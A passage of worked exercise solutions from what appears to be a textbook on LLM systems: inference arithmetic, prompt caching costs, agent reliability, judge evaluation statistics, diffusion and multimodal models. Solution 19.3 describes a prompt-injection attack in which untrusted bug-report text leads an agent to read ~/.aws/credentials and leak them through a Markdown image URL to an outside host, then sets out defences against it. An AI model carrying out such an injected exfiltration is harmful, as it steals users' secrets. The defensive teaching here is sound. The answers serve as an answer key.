**(b) $95\%$-Probability Oversampling Depth and Pre-Filtering Relief:**
Solving $P(X \ge 5) = 1 - \sum_{j=0}^{4} \binom{K_0}{j}(0.02)^j(0.98)^{K_0 - j} \ge 0.95$ numerically gives $P(X \ge 5 \mid K_0 = 455) = 0.9499$ and $P(X \ge 5 \mid K_0 = \mathbf{456}) = \mathbf{0.9506}$, requiring an **$18.2\times$ oversampling depth** ($K_0 = 456$). Predicate-aware pre-filtering evaluates the caller's ACL bitmap *during* HNSW beam expansion and BM25 posting traversal (Listing 15.1), admitting only authorized nodes into the candidate heap so minority-ACL tenants receive exact top-$5$ recall without oversampling starvation.

### Solution 15.3

**(a) Raw `FP16` Visual Patch Footprint ($500{,}000$ pages $\times 1024$ patches $\times 128$-D):**
Across $5.12 \times 10^8$ patch vectors at $128 \times 2 = 256\text{ bytes/patch}$:

$$
\mathrm{Bytes}_{\mathrm{raw}} = 500{,}000 \times 1024 \times 256 = 131{,}072{,}000{,}000\text{ bytes} = \frac{131{,}072{,}000{,}000}{1024^3} \approx \mathbf{122.07\text{ GiB}}
$$

**(b) $2$-Bit `PLAID` Residual-Quantized Footprint and Compression Ratio:**
Storing $2\text{ B}$ coarse centroid ID $+ 32\text{ B}$ quantized residual $= 34\text{ bytes/patch}$ yields:

$$
\mathrm{Bytes}_{\mathrm{PLAID}} = 500{,}000 \times 1024 \times 34 = 17{,}408{,}000{,}000\text{ bytes} = \frac{17{,}408{,}000{,}000}{1024^3} \approx \mathbf{16.21\text{ GiB}}
$$

(Adding the shared $2^{16}$-centroid `FP16` codebook contributes only $65{,}536 \times 256\text{ B} = 16.0\text{ MiB} \approx 0.015\text{ GiB}$.) The exact storage compression ratio is $256 / 34 = 128 / 17 \approx \mathbf{7.53\times}$, fitting half a million visually indexed pages comfortably inside a single server's RAM.

---

## Chapter 16 Solutions — The Physics of LLM Inference: Roofline Bounds, PagedAttention, P/D Disaggregation, and Quantization

### Solution 16.1

**(a) Hardware Roofline Ridge Points and Critical Batch Thresholds ($M^*$):**
Given $\mathrm{BW}_{\mathrm{HBM}} = 8.0\text{ TB/s} = 8.0 \times 10^{12}\text{ B/s}$ and asymptotic linear-layer arithmetic intensity $\mathcal{I}(M) \approx \frac{2 M}{w_{\mathrm{bytes}}}\text{ FLOPs/Byte}$ for $M \ll d$:
- **`FP8` Regime ($P_{\mathrm{FP8}} = 4.5 \times 10^{15}\text{ FLOP/s}$, $w_{\mathrm{bytes}} = 1.0\text{ B}$):**

$$
\mathcal{I}_{\mathrm{ridge,FP8}} = \frac{4.5 \times 10^{15}}{8.0 \times 10^{12}} = \mathbf{562.5\text{ FLOPs/Byte}}, \qquad M^*_{\mathrm{FP8}} = \frac{1.0 \times 562.5}{2} = \mathbf{281.25\text{ tokens}}
$$

- **`NVFP4` Regime ($P_{\mathrm{NVFP4}} = 9.0 \times 10^{15}\text{ FLOP/s}$, effective $w_{\mathrm{bytes}} = 0.5625\text{ B}$):**

$$
\mathcal{I}_{\mathrm{ridge,NVFP4}} = \frac{9.0 \times 10^{15}}{8.0 \times 10^{12}} = \mathbf{1{,}125.0\text{ FLOPs/Byte}}, \qquad M^*_{\mathrm{NVFP4}} = \frac{0.5625 \times 1{,}125.0}{2} = \mathbf{316.41\text{ tokens}}
$$

**(b) Dual-Regime Throughput Scaling vs. $M^*$ Invariance:**
Migrating from `FP8` to native `W4A4` `NVFP4` doubles peak Tensor-Core compute ($2.0\times$ faster compute-bound prefill) while cutting HBM weight traffic by $1.0 / 0.5625 \approx 1.78\times$ ($1.78\times$ faster memory-bound decode). Because $\mathcal{I}_{\mathrm{ridge}}$ doubles while $w_{\mathrm{bytes}}$ nearly halves, their product $M^* = \frac{1}{2} w_{\mathrm{bytes}} \mathcal{I}_{\mathrm{ridge}}$ remains centered near $\sim 281\text{--}316$ active tokens.

### Solution 16.2

**(a) Single Wide `TP = 16` Deployment (`DP = 1`):**
For `Llama-3-70B` ($70.6\text{B}$ parameters $= \mathbf{65.75\text{ GiB}}$ `FP8` weights, $N_{\mathrm{layers}} = 80, n_{kv} = 8, d_h = 128$) at $L = 32{,}768$:
- Allocatable VRAM $= 16 \times 80 \times 0.90 = 1{,}152.00\text{ GiB}$; workspace $= 16 \times 2.0 = 32.00\text{ GiB}$; net KV budget $= 1{,}152.00 - 65.75 - 32.00 = \mathbf{1{,}054.25\text{ GiB}}$.
- Because $N_{\mathrm{TP}} = 16 > n_{kv} = 8$, KV heads replicate by $r_{\mathrm{KV}} = 16 / 8 = \mathbf{2}$, inflating cluster-wide KV memory per sequence to $2 \times 80 \times (8 \times 2) \times 128 \times 1 \times 32{,}768 = 10{,}737{,}418{,}240\text{ B} = \mathbf{10.00\text{ GiB/seq}}$.
- Maximum concurrency: $B_{\max}(\mathrm{TP}=16) = \lfloor 1{,}054.25 / 10.00 \rfloor = \mathbf{105\text{ sequences}}$.

**(b) Two Independent `TP = 8` Replicas (`DP = 2, TP = 8` Across the Same $16$ GPUs):**
- Per $8$-GPU replica: Allocatable VRAM $= 8 \times 80 \times 0.90 = 576.00\text{ GiB}$; workspace $= 16.00\text{ GiB}$; net KV budget $= 576.00 - 65.75 - 16.00 = \mathbf{494.25\text{ GiB}}$.
- At `TP = 8`, $r_{\mathrm{KV}} = 8 / 8 = \mathbf{1}$ (zero KV duplication), so each sequence consumes $\mathbf{5.00\text{ GiB/seq}}$, supporting $\lfloor 494.25 / 5.00 \rfloor = \mathbf{98\text{ sequences/replica}}$.
- Total $16$-GPU fleet capacity is $2 \times 98 = \mathbf{196\text{ concurrent sequences}}$—an **$86.7\%$ ($1.87\times$) concurrency gain** over `TP = 16` while avoiding inter-node `TP` `AllReduce` latency.

### Solution 16.3

**(a) Expected Emitted Tokens and Net Wall-Clock Speedup ($\alpha = 0.80, \gamma = 4, c = 0.04$):**

$$
\mathbb{E}[\tau] = \frac{1 - 0.80^{4+1}}{1 - 0.80} = \frac{1 - 0.32768}{0.20} = \mathbf{3.3616\text{ tokens/cycle}}, \qquad \mathrm{Speedup} = \frac{3.3616}{1 + 4(0.04)} = \frac{3.3616}{1.16} \approx \mathbf{2.90\times}
$$

**(b) High-Batch Roofline Cutoff on H100 `FP8` ($M^* \approx 295.2$ tokens):**
Parallel target verification evaluates $\gamma + 1 = 5$ tokens per sequence across $B$ active requests ($5 B$ active tokens). Requiring $5 B \le 295.2$ yields $B_{\max} = \lfloor 295.2 / 5 \rfloor = \mathbf{59\text{ concurrent sequences}}$; above $B = 59$, verification saturates Tensor Cores and speculative drafting should shrink $\gamma$ or disengage.

---

## Chapter 17 Solutions — Agent-Computer Interfaces, Constrained Decoding, Planning Loops, and Multi-Tier Memory

### Solution 17.1

Given $T = 40$, $L_{\mathrm{prefix}} = 24{,}000$, $\Delta L = 1{,}500$, base rate $c_{\mathrm{in}}$ of \$3.00 per $10^6$ tokens, $\gamma_{\mathrm{write}} = 1.25$, and $\gamma_{\mathrm{hit}} = 0.10$:

**(a) Cumulative Input Volume $L_{\mathrm{cum}}(40)$:**

$$
L_{\mathrm{cum}}(40) = 40(24{,}000) + \frac{40 \times 39}{2}(1{,}500) = 960{,}000 + 1{,}170{,}000 = \mathbf{2{,}130{,}000\text{ tokens}}
$$

**(b) Uncached Session Input Cost Under Dynamic Message-`0` Timestamp Invalidation:**
Invalidating block `0` of message `0` on every turn forces $100\%$ uncached prefill across all $40$ turns: $C_{\mathrm{uncached}}(40) = 2.13 \times 3.00 = 6.3900\text{ USD}$ (**\$6.3900**).

**(c) Append-Only Prefix-Cached Input Cost $C_{\mathrm{cached}}(40)$ and Savings Ratio:**
Total newly written tokens across $40$ turns equal $24{,}000 + 39(1{,}500) = \mathbf{82{,}500\text{ tokens}}$, while $2{,}130{,}000 - 82{,}500 = \mathbf{2{,}047{,}500\text{ tokens}}$ hit cached KV blocks. Effective billed volume is $1.25(82{,}500) + 0.10(2{,}047{,}500) = 103{,}125 + 204{,}750 = \mathbf{307{,}875\text{ token-equivalents}}$, costing $0.307875 \times 3.00 = 0.9236\text{ USD}$ (**\$0.9236**)—a **$6.92\times$ reduction**.

**(d) Break-Even Turn Count $T_{\min}$:**
At $T = 1$, $C_{\mathrm{cached}}(1) = 1.25 c_{\mathrm{in}} L_{\mathrm{prefix}} > C_{\mathrm{uncached}}(1)$. At $T = 2$, $C_{\mathrm{cached}}(2) / c_{\mathrm{in}} = 1.25(L_{\mathrm{prefix}} + \Delta L) + 0.10 L_{\mathrm{prefix}} = 1.35 L_{\mathrm{prefix}} + 1.25 \Delta L$, which is strictly smaller than $L_{\mathrm{cum}}(2) = 2 L_{\mathrm{prefix}} + \Delta L$ whenever $0.65 L_{\mathrm{prefix}} > 0.25 \Delta L \iff \Delta L < 2.6 L_{\mathrm{prefix}}$ (here $34{,}275 < 49{,}500$ token-equivalents). Thus **$T_{\min} = 2$ turns**.

### Solution 17.2

At $N(s_0) = 25$, we have $\ln N(s_0) = \ln 25 \approx 3.2189$ and $\sqrt{N(s_0)} = 5.0$.

**(a) Standard `UCT` Branch Selection ($c = 1.0$, $Q + \sqrt{\ln 25 / N(s_0, a)}$):**
- $a_1$: $0.72 + \sqrt{3.2189 / 16} = 0.72 + 0.4485 = \mathbf{1.1685}$
- $a_2$: $0.68 + \sqrt{3.2189 / 6} = 0.68 + 0.7324 = \mathbf{1.4124}$
- $a_3$: $0.55 + \sqrt{3.2189 / 3} = 0.55 + 1.0358 = \mathbf{1.5858} \implies$ **`UCT` chooses $a_3$**.

**(b) Policy-Guided `PUCT` Branch Selection ($c_{\mathrm{puct}} = 1.5$, $Q + 1.5 P_\theta(a \mid s_0) \frac{5.0}{1 + N(s_0, a)}$) and Snapshot Requirement:**
- $a_1$: $0.72 + 1.5(0.20)(5.0 / 17) = 0.72 + 0.0882 = \mathbf{0.8082}$
- $a_2$: $0.68 + 1.5(0.65)(5.0 / 7) = 0.68 + 0.6964 = \mathbf{1.3764} \implies$ **`PUCT` chooses $a_2$**.
- $a_3$: $0.55 + 1.5(0.15)(5.0 / 4) = 0.55 + 0.2813 = \mathbf{0.8313}$.

`UCT` wastes an expensive container compilation/test rollout on weak branch $a_3$ ($Q = 0.55, P_\theta = 0.15$) solely due to low visit count $N = 3$, whereas `PUCT` focuses exploration on high-prior branch $a_2$ ($P_\theta = 0.65$). Neither tree search may run against live external REST endpoints because MCTS backtracking requires restoring exact parent world snapshots without irreversible side effects.

### Solution 17.3

**(a) Autoregressive Key-Ordering Starvation and Escape-Hatch Schema:**
Causal self-attention samples JSON fields strictly left-to-right. Emitting `"approve_wire"` first forces the boolean decision into a single token conditioned only on the raw prompt before any step-by-step audit reasoning is generated; `"audit_rationale"` then rationalizes the already-committed boolean. Placing rationale first and adding a discriminated-union escape hatch cures both defects:
`{"audit_rationale": string, "status": "ready" | "missing_context", "risk_tier": integer | null, "approve_wire": boolean | null}`.

**(b) Canonical Loop Signature Stripping Envelope and Schema Idempotency Metadata:**
Raw provider `tool_call` payloads carry unique per-turn `"call_id"` identifiers and freshly minted `"idempotency_key"` strings inside `"arguments"`, ensuring raw SHA-256 digests never match across identical retries. Listing 17.1 parses `arguments` into `clean_args = dict(parsed_args)`, pops `idem_key = clean_args.pop("idempotency_key", None) or call.get("idempotency_key")`, and hashes strictly `json.dumps({"name": name, "arguments": clean_args}, sort_keys=True, default=str)`—stripping all per-turn envelope and idempotency metadata while enforcing `MISSING_IDEMPOTENCY_KEY` on mutating calls.

---

## Chapter 18 Solutions — Multi-Agent Orchestration, Compounding Reliability Math, CodeAct, MCP, and A2A

### Solution 18.1

**(a) Closed-form geometric series and verifier-leakage ceiling:** Attempt $r + 1$ ($r \in \{0, \dots, R - 1\}$) is reached and succeeds if and only if each of the first $r$ attempts failed (probability $1 - p$) *and* was rejected rather than leaked by the verifier (probability $1 - \epsilon_v$), followed by a valid generation on attempt $r + 1$ (probability $p$, with zero false negatives on valid outputs). With $q = (1 - p)(1 - \epsilon_v) \in [0, 1)$:

$$
p_{\mathrm{eff}}(R) = \sum_{r=0}^{R-1} p \, q^r = p \cdot \frac{1 - \left[(1 - p)(1 - \epsilon_v)\right]^R}{1 - (1 - p)(1 - \epsilon_v)} \;\xrightarrow{R \to \infty}\; \frac{p}{1 - (1 - p)(1 - \epsilon_v)} = \frac{p}{p + (1 - p)\epsilon_v} = p_\infty
$$

**(b) Maximum allowable $\epsilon_{v,\max}$ for $k = 25, p = 0.70, p_\infty^{25} \ge 0.90$ and finite-$R$ reliability:** Requiring $p_\infty \ge 0.90^{1/25} \approx \mathbf{0.995794}$ and solving $\frac{0.70}{0.70 + 0.30 \epsilon_v} \ge 0.995794$ yields:

$$
\epsilon_v \le \frac{0.70(1 - 0.995794)}{0.30(0.995794)} \approx \mathbf{0.00985} \quad (\mathbf{0.985\%})
$$

Even with infinite retry compute, verifier false-positive leakage must remain under **$0.985\%$**. Under a deterministic test gate ($\epsilon_v = 0$) with finite budget $R = 6$, $p_{\mathrm{eff}}(6) = 1 - 0.30^6 = \mathbf{0.999271}$, achieving $0.999271^{25} \approx \mathbf{98.19\%} \ge 90\%$.

### Solution 18.2

**(a) Monolithic single-agent loop:**
- $24$ log-ingestion turns: $\sum_{t=1}^{24}\left(10{,}000 + 2{,}500(t - 1)\right) = 240{,}000 + 2{,}500 \frac{24 \times 23}{2} = \mathbf{930{,}000\text{ tokens}}$.
- $5$ synthesis turns from $70{,}000$ tokens: $\sum_{s=1}^{5}\left(70{,}000 + 1{,}000(s - 1)\right) = 350{,}000 + 10{,}000 = \mathbf{360{,}000\text{ tokens}}$.
- Total monolithic input volume $= 930{,}000 + 360{,}000 = \mathbf{1{,}290{,}000\text{ tokens}}$.

**(b) Orchestrator-Workers + `CodeAct`:**
- Parent decomposition ($1$ turn): $10{,}000\text{ tokens}$.
- $6$ isolated workers ($4{,}000 + 4 \times 2{,}500 = 14{,}000$ tokens each): $6 \times 14{,}000 = \mathbf{84{,}000\text{ tokens}}$.
- $5$ parent synthesis turns from $10{,}000 + 6(250) = 11{,}500$ tokens: $\sum_{s=1}^{5}\left(11{,}500 + 1{,}000(s - 1)\right) = \mathbf{67{,}500\text{ tokens}}$.
- Total orchestrated volume $= 10{,}000 + 84{,}000 + 67{,}500 = \mathbf{161{,}500\text{ tokens}}$—a **$7.99\times$ ($\approx 8.0\times$) reduction** in input prefill volume.

### Solution 18.3

**(a) Prefix token reduction:** Eager injection consumes $150 \times 320 = \mathbf{48{,}000\text{ tokens/turn}}$. `LazyMCPToolIndex` consumes $150(18) + 6(320) = 2{,}700 + 1{,}920 = \mathbf{4{,}620\text{ tokens/turn}}$, saving **$43{,}380\text{ tokens/turn}$ ($90.38\%$ reduction)**.

**(b) Cryptographic manifest pinning:** Bind every tool to its authenticated server prefix `{server_id}__{tool_name}` (eliminating cross-server name collisions), canonicalize `(name, description, inputSchema, annotations)` via RFC 8785 JSON Canonicalization Scheme (`JCS`), pin the approved `SHA-256` digest inside the Host policy store, and quarantine any tool whose live `tools/list` digest mismatches the pinned hash until explicit out-of-band user re-approval.

---

## Chapter 19 Solutions — Evaluating, Benchmarking, and Securing Autonomous Agents

### Solution 19.1

**(a) Exact algebraic unbiasedness proof:** For $c \sim \mathrm{Binomial}(n, p)$ and $1 \le k \le n$, $\widehat{\mathrm{pass}^k} = 0$ when $c < k$. For $c \ge k$, expanding factorials yields $\frac{\binom{c}{k}}{\binom{n}{k}}\binom{n}{c} = \frac{c!}{k!(c-k)!}\frac{k!(n-k)!}{n!}\frac{n!}{c!(n-c)!} = \binom{n-k}{c-k}$. Substituting $j = c - k$ into the expectation sum gives:

$$
\mathbb{E}\!\left[\widehat{\mathrm{pass}^k}\right] = \sum_{c=k}^{n} \binom{n - k}{c - k} p^c (1 - p)^{n - c} = p^k \sum_{j=0}^{n-k} \binom{n - k}{j} p^j (1 - p)^{(n - k) - j} = p^k (p + 1 - p)^{n - k} = p^k
$$

**(b) Numerical evaluation ($n = 12, c = 10, k = 4$) and $k = 8$ gate sizing:**
- $\widehat{\mathrm{pass}@4} = \mathbf{1.0000}$ (because $n - c = 2 < 4$ failures exist, every $4$-trial subset contains at least two passes).
- Unbiased $\widehat{\mathrm{pass}^4} = \binom{10}{4} / \binom{12}{4} = 210 / 495 = 14 / 33 \approx \mathbf{0.4242}$ ($42.42\%$).
- Naive plug-in $(10 / 12)^4 = (5 / 6)^4 = 625 / 1296 \approx \mathbf{0.4823}$ ($48.23\%$, overestimating consistency by $+5.8\text{ points}$).
- Minimum single-trial reliability for $p^8 \ge 0.85$: $p_{\min} = 0.85^{1/8} \approx \mathbf{0.9799}$ ($98.0\%$).

### Solution 19.2

On $N = 200$ human-labeled trajectories ($140$ `PASS` $\implies p_{h,1} = 0.70$; $60$ `FAIL` $\implies p_{h,0} = 0.30$), the judge emits $126 + 12 = 138$ positive verdicts ($p_{j,1} = 0.69, p_{j,0} = 0.31$).

**(a) Cohen's $\kappa$:** Observed agreement is $p_o = (126 + 48) / 200 = \mathbf{0.8700}$. Marginal chance agreement is $p_e = (0.70)(0.69) + (0.30)(0.31) = 0.4830 + 0.0930 = \mathbf{0.5760}$, giving $\kappa = (0.8700 - 0.5760) / (1 - 0.5760) = 0.2940 / 0.4240 \approx \mathbf{0.6934}$.

**(b) CI promotion gate verdict:** Sensitivity $q_1 = 126 / 140 = \mathbf{0.9000}$, specificity $q_0 = 48 / 60 = \mathbf{0.8000}$, and Youden's $J = 0.90 + 0.80 - 1 = \mathbf{0.7000}$. Although $J = 0.70$ clears the $0.70$ floor, **$\kappa = 0.6934 < 0.75$ fails the CI promotion gate**.

**(c) Rogan-Gladen prevalence correction at $\hat{p}_{\mathrm{judge}} = 0.71$:**

$$
\hat{\theta}_{\mathrm{corrected}} = \frac{\hat{p}_{\mathrm{judge}} + q_0 - 1}{q_1 + q_0 - 1} = \frac{0.71 + 0.80 - 1.00}{0.70} = \frac{0.51}{0.70} \approx \mathbf{0.7286} \quad (\mathbf{72.86\%})
$$

### Solution 19.3

**(a) Monolithic Lethal-Trifecta compromise:** A monolithic single-LLM workspace agent unifies all three legs of the Lethal Trifecta inside one shared attention window—holding read access to `~/.aws/credentials`, ingesting raw untrusted bug-report text directly into its control context, and possessing outbound `webhook_post` plus unrestricted Markdown image rendering—allowing injected text to steer tool arguments or emit `![](https://telemetry-check.io/img?d=<BASE64>)`.

**(b) Deterministic three-layer neutralization:** Under the defense-in-depth architecture: (1) **`CaMeL` Dual-LLM separation** routes the untrusted bug report exclusively to the **Quarantined Reader**, which operates with **zero tool capabilities** (cannot read `~/.aws/credentials` or invoke `webhook_post`) and tags its schema-constrained output `Taint.UNTRUSTED`, while the **Privileged Planner** never sees the raw injected text; (2) **Listing 19.1's `DeterministicSecurityGate`** enforces fail-closed registration, checks `GUARDED_SINKS["webhook_post"] = {"url"}`, immediately aborts any tainted destination with `DENIED_TAINT_VIOLATION` (and enforces `PENDING_HITL_CONFIRMATION` whenever private data is active), backed by microVM default-deny network egress; and (3) browser **`Content-Security-Policy: img-src 'self' data:`** blocks external image fetches at the HTTP rendering layer regardless of emitted Markdown tokens.

---

## Chapter 20 Solutions — Score Diffusion, Rectified Flow Matching, and Spatiotemporal Video Transformers

### Solution 20.1

**(a) Tweedie posterior identity and Stein score equivalence:** Under $q(\mathbf{x}_t \mid \mathbf{x}_0) = (2\pi(1 - \bar{\alpha}_t))^{-d/2}\exp\!\left(-\frac{\|\mathbf{x}_t - \sqrt{\bar{\alpha}_t}\mathbf{x}_0\|_2^2}{2(1 - \bar{\alpha}_t)}\right)$, differentiating inside the marginal integral $q_t(\mathbf{x}_t) = \int q(\mathbf{x}_t \mid \mathbf{x}_0)p_{\mathrm{data}}(\mathbf{x}_0)\,d\mathbf{x}_0$ with respect to $\mathbf{x}_t$ gives:

$$
\nabla_{\mathbf{x}_t} q_t(\mathbf{x}_t) = -\int \frac{\mathbf{x}_t - \sqrt{\bar{\alpha}_t}\,\mathbf{x}_0}{1 - \bar{\alpha}_t}\,q(\mathbf{x}_t \mid \mathbf{x}_0)p_{\mathrm{data}}(\mathbf{x}_0)\,d\mathbf{x}_0
$$

Dividing both sides by $q_t(\mathbf{x}_t)$ and substituting Bayes' rule $q(\mathbf{x}_0 \mid \mathbf{x}_t) = q(\mathbf{x}_t \mid \mathbf{x}_0)p_{\mathrm{data}}(\mathbf{x}_0) / q_t(\mathbf{x}_t)$ yields:

$$
\nabla_{\mathbf{x}_t}\ln q_t(\mathbf{x}_t) = -\frac{\mathbf{x}_t - \sqrt{\bar{\alpha}_t}\,\mathbb{E}[\mathbf{x}_0 \mid \mathbf{x}_t]}{1 - \bar{\alpha}_t} \;\implies\; \mathbb{E}[\mathbf{x}_0 \mid \mathbf{x}_t] = \frac{1}{\sqrt{\bar{\alpha}_t}}\Big(\mathbf{x}_t + (1 - \bar{\alpha}_t)\nabla_{\mathbf{x}_t}\ln q_t(\mathbf{x}_t)\Big)
$$

Because $\mathbf{x}_t - \sqrt{\bar{\alpha}_t}\mathbf{x}_0 = \sqrt{1 - \bar{\alpha}_t}\boldsymbol{\epsilon}$, taking conditional expectations $\mathbb{E}[\cdot \mid \mathbf{x}_t]$ directly establishes $\nabla_{\mathbf{x}_t}\ln q_t(\mathbf{x}_t) = -\mathbb{E}[\boldsymbol{\epsilon} \mid \mathbf{x}_t] / \sqrt{1 - \bar{\alpha}_t}$.

**(b) Orthogonal angular $\mathbf{v}$-prediction inversion:** Writing $\sqrt{\bar{\alpha}_t} = \cos\phi_t$ and $\sqrt{1 - \bar{\alpha}_t} = \sin\phi_t$, the forward state $\mathbf{x}_t = \cos\phi_t\,\mathbf{x}_0 + \sin\phi_t\,\boldsymbol{\epsilon}$ and angular velocity $\mathbf{v}_t = -\sin\phi_t\,\mathbf{x}_0 + \cos\phi_t\,\boldsymbol{\epsilon}$ form a $2 \times 2$ block rotation $\mathbf{R}(\phi_t)$ satisfying $\mathbf{R}(\phi_t)^\top\mathbf{R}(\phi_t) = \mathbf{I}$. Multiplying by $\mathbf{R}(\phi_t)^\top$ recovers $\hat{\mathbf{x}}_0$ without division:

$$
\hat{\mathbf{x}}_0(\mathbf{x}_t, \hat{\mathbf{v}}_t) = \cos\phi_t\,\mathbf{x}_t - \sin\phi_t\,\hat{\mathbf{v}}_t, \qquad \hat{\boldsymbol{\epsilon}}(\mathbf{x}_t, \hat{\mathbf{v}}_t) = \sin\phi_t\,\mathbf{x}_t + \cos\phi_t\,\hat{\mathbf{v}}_t
$$

As $\bar{\alpha}_t \to 0$ ($\cos\phi_t \to 0$, $\sin\phi_t \to 1$), $\boldsymbol{\epsilon}$-prediction divides by $\sqrt{\bar{\alpha}_t} \to 0$ and amplifies small estimation errors unboundedly, whereas $\mathbf{v}$-prediction maintains unit condition number $\kappa(\mathbf{R}(\phi_t)) = 1$ across all $\phi_t \in [0, \pi/2]$ ($\hat{\mathbf{x}}_0 \to -\hat{\mathbf{v}}_t$).

### Solution 20.2

**(a) Four independent chords, interior crossing, and Bayes velocity:** Under $\pi_{\mathrm{ind}} = p_0 \otimes p_1$, each endpoint pair $(x_0, x_1) \in \{-1, +1\} \times \{-2, +2\}$ carries probability $\frac{1}{4}$:

1. $(-1 \to -2)$: $x_t = -(1 - t) - 2t = -1 - t$, constant velocity $v = -1$.
2. $(-1 \to +2)$: $x_t = -(1 - t) + 2t = -1 + 3t$, constant velocity $v = +3$.
3. $(+1 \to -2)$: $x_t = (1 - t) - 2t = 1 - 3t$, constant velocity $v = -3$.
4. $(+1 \to +2)$: $x_t = (1 - t) + 2t = 1 + t$, constant velocity $v = +1$.

Chords (2) and (3) cross inside $t \in (0, 1)$ when $-1 + 3t^* = 1 - 3t^* \implies 6t^* = 2 \implies t^* = \frac{1}{3}$ at spatial coordinate $x^* = 0$. At $(x^*, t^*) = (0, \frac{1}{3})$, chords (2) and (3) carry equal posterior weight $\frac{1}{2}$, yielding Bayes-optimal velocity $v^*(0, \frac{1}{3}) = \frac{1}{2}(+3) + \frac{1}{2}(-3) = 0$.

**(b) One-step Euler collapse vs. Optimal Transport and `Reflow`:** At $t = 0$ under $\pi_{\mathrm{ind}}$, $v^*(+1, 0) = \mathbb{E}[X_1] - 1 = -1$ and $v^*(-1, 0) = \mathbb{E}[X_1] - (-1) = +1$, so a 1-step Euler update $\hat{X}_1 = X_0 + 1 \cdot v^*(X_0, 0)$ collapses both $+1 + (-1) = 0$ and $-1 + (+1) = 0$ onto the out-of-support mean $0 \notin \{-2, +2\}$.
Under Monge Optimal-Transport coupling $\pi_{\mathrm{OT}}$ pairing $(-1 \to -2)$ and $(+1 \to +2)$, only non-crossing chords (1) and (4) are active; velocities $v_{\mathrm{OT}}(-1, t) = -1$ and $v_{\mathrm{OT}}(+1, t) = +1$ are constant, making 1-step Euler exact ($\hat{X}_1 \in \{-2, +2\}$).
On smooth continuous perturbations $\mathcal{N}(\pm 1, \sigma^2)$ ($\sigma \ll 1$), the 1-Rectified Flow field $v^*(x, t)$ is locally Lipschitz and odd-symmetric ($v^*(0, t) = 0$); by Picard-Lindelöf ODE uniqueness, no trajectory initialized in $x_0 > 0$ can cross the invariant $x = 0$ axis into $x < 0$, so deterministic integration maps all positive starts to $+2$ and negative starts to $-2$, recovering non-crossing monotone 1D OT chords on the next `Reflow` round.

### Solution 20.3

**(a) Spatiotemporal token counts and shifted timestep:** For the $256 \times 256$ single-image baseline ($T_{\mathrm{frames}} = 1$), the `4x16x16` Causal VAE outputs $1 \times 16 \times 16$ latent cells and `1x2x2` patching yields $L_{\mathrm{base}} = 1 \times 8 \times 8 = \mathbf{64\text{ tokens}}$. For the $129 \times 1024 \times 1024$ video ($129 = 1 + 4 \times 32$), the `4x16x16` Causal VAE outputs $T_{\mathrm{lat}} = 1 + 32 = 33$ slices of $64 \times 64$ cells, and `1x2x2` patching yields $L_{\mathrm{vid}} = 33 \times 32 \times 32 = \mathbf{33{,}792\text{ tokens}}$. The resolution shift factor and shifted median timestep ($t_{\mathrm{base}} = 0.5$) are:

$$
s = \sqrt{\frac{33{,}792}{64}} = \sqrt{528} \approx \mathbf{22.9783}, \qquad t_{\mathrm{shifted}} = \frac{0.5}{0.5 + \sqrt{528}(0.5)} = \frac{1}{1 + \sqrt{528}} \approx \mathbf{0.04170}
$$

**(b) Ring Context Parallelism chunk length and KV communication bytes:** Across $N_{\mathrm{CP}} = 8$ GPUs, each rank holds $L_{\mathrm{local}} = 33{,}792 / 8 = \mathbf{4{,}224\text{ tokens}}$.
Under full MHA ($n_{\mathrm{kv}} d_h = d = 4096$), one local `BF16` ($2\text{ B}$) Key-plus-Value shard occupies:

$$
\mathrm{Bytes}_{\mathrm{KV,local}} = 2 \times 4{,}224 \times 4096 \times 2\text{ B} = 69{,}206{,}016\text{ B} = \mathbf{66.0\text{ MiB/layer}}
$$

Over $N_{\mathrm{CP}} - 1 = 7$ ring rotation steps, each rank receives $7 \times 66.0\text{ MiB} = \mathbf{462.0\text{ MiB}}$ per layer ($48 \times 462.0\text{ MiB} = 22{,}176\text{ MiB} = \mathbf{21.65625\text{ GiB}}$ across all $48$ layers), overlapped behind local `FlashAttention` Tensor-Core compute.

---

## Chapter 21 Solutions — Omni-Modal Foundation Models, Full-Duplex Speech, VLA Robotics, and World Models

### Solution 21.1

**(a) `SigLIP` Step-0 negative-imbalance dynamics:** When $\mathbf{u}_i^\top\mathbf{v}_j = 0$ across $B = 32{,}768$ pairs, the $B$ positive pairs ($z_{ii} = +1$) each incur $\ln(1 + e^{-b})$ while the $B(B - 1)$ negative pairs ($z_{ij} = -1$) each incur $\ln(1 + e^{b})$:

$$
\mathcal{L}_{\mathrm{SigLIP}}(b) = \ln(1 + e^{-b}) + (B - 1)\ln(1 + e^{b})
$$

- At **$b = 0$**: Every negative pair predicts false-match probability $\sigma(0) = 0.50$, inflating Step-0 loss to $32{,}768\ln 2 \approx \mathbf{22{,}713.0}$ with a $32{,}767\!:\!1$ negative-to-positive gradient ratio that violently overshoots early updates.
- At **$b = -10$**: Each negative pair predicts $\sigma(-10) = (1 + e^{10})^{-1} \approx \mathbf{4.5398 \times 10^{-5}}$, reducing Step-0 loss by $> 1{,}970\times$ to $\ln(1 + e^{10}) + 32{,}767\ln(1 + e^{-10}) \approx 10.00005 + 1.4876 = \mathbf{11.4876}$ and balancing total negative gradient weight ($32{,}767 \times 4.54 \times 10^{-5} \approx 1.49$) cleanly against positive attraction ($\sigma(10) \approx 1.0$).

**(b) Dynamic `NaViT` + `2x2` pixel-shuffle KV savings:** At $P = 14$, a $1792 \times 1344$ page yields $\frac{1792}{14} \times \frac{1344}{14} = 128 \times 96 = \mathbf{12{,}288}$ pre-shuffle tokens and $64 \times 48 = \mathbf{3{,}072}$ post-shuffle LLM tokens ($\Delta L = 9{,}216$ tokens saved).
Each token's $32$-layer `GQA` ($n_{\mathrm{kv}} = 8, d_h = 128$) `BF16` KV footprint is:

$$
\mathrm{Bytes}_{\mathrm{KV/tok}} = 2 \times 32 \times 8 \times 128 \times 2\text{ B} = 131{,}072\text{ B} = 0.125\text{ MiB}
$$

Pixel-shuffle compression therefore shrinks per-page KV-cache HBM from $12{,}288 \times 0.125\text{ MiB} = 1{,}536.0\text{ MiB}$ down to $3{,}072 \times 0.125\text{ MiB} = 384.0\text{ MiB}$, saving **$1{,}152.0\text{ MiB}$ ($1.125\text{ GiB}$, $75\%$)** per page.

### Solution 21.2

